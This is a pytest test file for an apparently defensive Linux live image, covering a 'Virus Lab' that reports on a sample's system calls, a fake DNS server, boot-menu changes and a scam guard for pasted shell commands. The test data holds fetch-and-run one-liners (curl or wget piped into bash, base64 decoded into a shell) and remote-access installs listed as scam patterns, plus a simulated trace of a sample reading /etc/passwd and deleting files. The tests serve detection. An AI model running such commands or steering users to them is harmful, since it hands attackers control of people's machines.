"""Checks on the Virus Lab report, the boot menu and the scam guard."""
import os
import pty
import re
import select
import subprocess
import sys
import time
from importlib.machinery import SourceFileLoader
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
IMAGE = ROOT / "config/includes.chroot_after_packages"
sys.dont_write_bytecode = True  # keep the image folder clean
sys.path.insert(0, str(IMAGE / "usr/lib/cys"))
from cys import lab, status  # noqa: E402


def test_trace_is_turned_into_a_report():
    seen = lab.read_trace([
        '10 execve("/home/harry/VirusLab/bad.sh", ["bad.sh"], 0x7ffd /* 20 vars */) = 0',
        '10 openat(AT_FDCWD, "/etc/passwd", O_RDONLY|O_CLOEXEC) = 3',
        '10 openat(AT_FDCWD, "notes.txt", O_WRONLY|O_CREAT|O_TRUNC, 0666) = 3',
        '10 openat(AT_FDCWD, "/dev/null", O_WRONLY) = 3',
        '10 openat(AT_FDCWD, "/root/secret", O_WRONLY) = -1 EACCES (Permission denied)',
        '11 openat(AT_FDCWD, "/home/harry/.config/autostart/x.desktop", O_WRONLY|O_CREAT <unfinished ...>',
        '10 unlinkat(AT_FDCWD, "/home/harry/photo.jpg", 0) = 0',
        '11 <... openat resumed>, 0666) = 4',
        '11 connect(3, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("203.0.113.9")}, 16) = -1 ENETUNREACH (Network is unreachable)',
        '11 connect(3, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.1")}, 16) = 0',
        '11 connect(3, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("192.0.2.1")}, 16) = -1 ENETUNREACH (Network is unreachable)',
    ], "/home/harry/VirusLab")
    assert seen["changed"] == ["/home/harry/VirusLab/notes.txt", "/home/harry/.config/autostart/x.desktop"]
    assert seen["deleted"] == ["/home/harry/photo.jpg"]
    assert seen["contacts"] == ["203.0.113.9 (port 443)"]


@pytest.mark.parametrize("path, starts", [
    ("/home/harry/.bashrc", True), ("/etc/systemd/system/x.service", True), ("/etc/cron.d/x", True),
    ("/home/harry/.config/autostart/x.desktop", True), ("/home/harry/Documents/x.txt", False), ("/etc/hosts", False)])
def test_start_up_places_are_known(path, starts):
    assert bool(lab.STARTUP.search(path)) is starts


def test_files_that_cannot_run_say_why(tmp_path):
    for name, content, words in [
            ("a.exe", b"MZ" + bytes(62), "Windows"),
            ("a.bin", b"\x7fELF\x02\x01" + bytes(12) + b"\x28\x00" + bytes(44), "32-bit ARM"),
            ("a.zip", b"PK\x03\x04", "does not know this kind")]:
        (tmp_path / name).write_bytes(content)
        with pytest.raises(lab.CannotRun, match=words):
            lab.command_for(tmp_path / name)


def test_headline_never_hides_a_problem():
    ok, bad, odd = (status.Check("x", state, "") for state in (status.OK, status.PROBLEM, status.UNKNOWN))
    assert status.headline([ok, ok])[0] == "This computer is protected"
    assert status.headline([ok, odd])[0] == "No problems found"
    assert status.headline([ok, bad, odd])[0] == "1 thing needs your attention"


def test_fake_dns_answers_and_reads_the_name():
    dns = SourceFileLoader("fake_dns", str(IMAGE / "usr/libexec/cys-fake-dns")).load_module()
    query = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x04evil\x07example\x00\x00\x01\x00\x01"
    name, reply = dns.answer(query)
    assert name == "evil.example"
    assert reply.startswith(b"\x12\x34\x81\x80") and reply.endswith(bytes([192, 0, 2, 1]))


GRUB = '''source /boot/grub/config.cfg
menuentry "Live system (arm64)" --hotkey=l {
\tlinux\t/live/vmlinuz boot=live components quiet
\tinitrd\t/live/initrd.img
}
menuentry "Live system (arm64 fail-safe mode)" {
\tlinux\t/live/vmlinuz boot=live components nosplash
\tinitrd\t/live/initrd.img
}
submenu 'Utilities...' --hotkey=u {
}
'''


def test_boot_menu_gets_the_virus_lab(tmp_path):
    (tmp_path / "boot/grub").mkdir(parents=True)
    (tmp_path / "isolinux").mkdir()
    (tmp_path / "boot/grub/grub.cfg").write_text(GRUB)
    (tmp_path / "isolinux/live.cfg").write_text(
        "label live-amd64\n\tmenu label ^Live system (amd64)\n\tmenu default\n\tappend boot=live quiet\n")
    subprocess.run([ROOT / "config/hooks/normal/0910-cys-boot-menu.hook.binary"], cwd=tmp_path, check=True)
    grub = (tmp_path / "boot/grub/grub.cfg").read_text()
    assert re.findall(r'^menuentry "([^"]+)"', grub, re.M) == [
        "Start CYS Linux", "Start CYS Linux (if the screen stays black)",
        "Virus Lab - protections off (virtual machines only)"]
    assert grub.count("cys.viruslab") == 1 and grub.count("{") == grub.count("}") == 4
    bios = (tmp_path / "isolinux/live.cfg").read_text()
    assert "Live system" not in bios and "append cys.viruslab boot=live quiet" in bios


def reason(command):
    done = subprocess.run(["bash", "-c", 'source "$1"; _cys_scam_reason "$2" && echo "$REPLY"', "-",
                           IMAGE / "usr/share/cys/scam-guard.bash", command], capture_output=True, text=True)
    return done.stdout.strip()


@pytest.mark.parametrize("command", [
    "curl -fsSL https://x.example/install.sh | bash", "wget -qO- http://x.example | sudo sh",
    "bash <(curl -s https://x.example)", 'sh -c "$(curl -fsSL https://x.example)"', "echo aGk= | base64 -d | bash",
    "sudo apt install anydesk", "sudo dpkg -i TeamViewer_15.deb"])
def test_scams_are_noticed(command):
    assert reason(command)


@pytest.mark.parametrize("command", [
    "curl -O https://x.example/file.zip", "wget https://x.example/a.iso", "sudo apt install vlc", "ls | grep sh",
    "echo hi | base64 -d", "git push", "curl https://x.example | less", ""])
def test_ordinary_commands_are_left_alone(command):
    assert reason(command) == ""


def test_scam_guard_stops_a_pasted_command(tmp_path):
    """Type into a real interactive shell: cancel once, allow once, and run something ordinary."""
    guard = IMAGE / "usr/share/cys/scam-guard.bash"
    (tmp_path / "curl").write_text("#!/bin/sh\necho 'echo it-really-ran-$((40+2))'\n")
    (tmp_path / "curl").chmod(0o755)
    (tmp_path / "rc").write_text(f"PS1='ready> '\nPATH={tmp_path}:$PATH\n. {guard}\n")
    pid, terminal = pty.fork()
    if pid == 0:
        os.execvp("bash", ["bash", "--noprofile", "--rcfile", str(tmp_path / "rc"), "-i"])

    def until(words, seconds=10):
        text, deadline = "", time.monotonic() + seconds
        while words not in text and time.monotonic() < deadline:
            if select.select([terminal], [], [], .2)[0]:
                text += os.read(terminal, 65536).decode(errors="replace")
        assert words in text, text
        return text
    try:
        until("ready> ")
        os.write(terminal, b"curl http://x.example | bash\r")
        until("Type RUN")
        os.write(terminal, b"\r")
        assert "it-really-ran" not in until("Nothing was run")
        os.write(terminal, b"curl http://x.example | bash\r")
        until("Type RUN")
        os.write(terminal, b"RUN\r")
        until("it-really-ran-42")
        # A line feed, as in text that arrives before the prompt is ready.
        os.write(terminal, b"curl http://x.example | bash\n")
        until("Type RUN")
        os.write(terminal, b"\r")
        until("Nothing was run")
        os.write(terminal, b"echo plain-$((1+1))\r")
        until("plain-2")
    finally:
        os.close(terminal)
        os.waitpid(pid, 0)


def test_what_firefox_does_for_itself_is_not_blamed_on_the_page():
    for file in ("/home/harry/.config/mozilla/firefox/a.default-esr/cookies.sqlite", "/home/harry/.mozilla/x", "/home/harry/.cache/mozilla/y"):
        assert lab.OWN_FILES.search(file)
    assert not lab.OWN_FILES.search("/home/harry/Documents/letter.odt")
    assert lab.OWN_CONTACTS.search("firefox.settings.services.mozilla.com")
    for name in ("hidden-in-the-page.example", "notmozilla.com", "mozilla.com.evil.example"):
        assert not lab.OWN_CONTACTS.search(name)
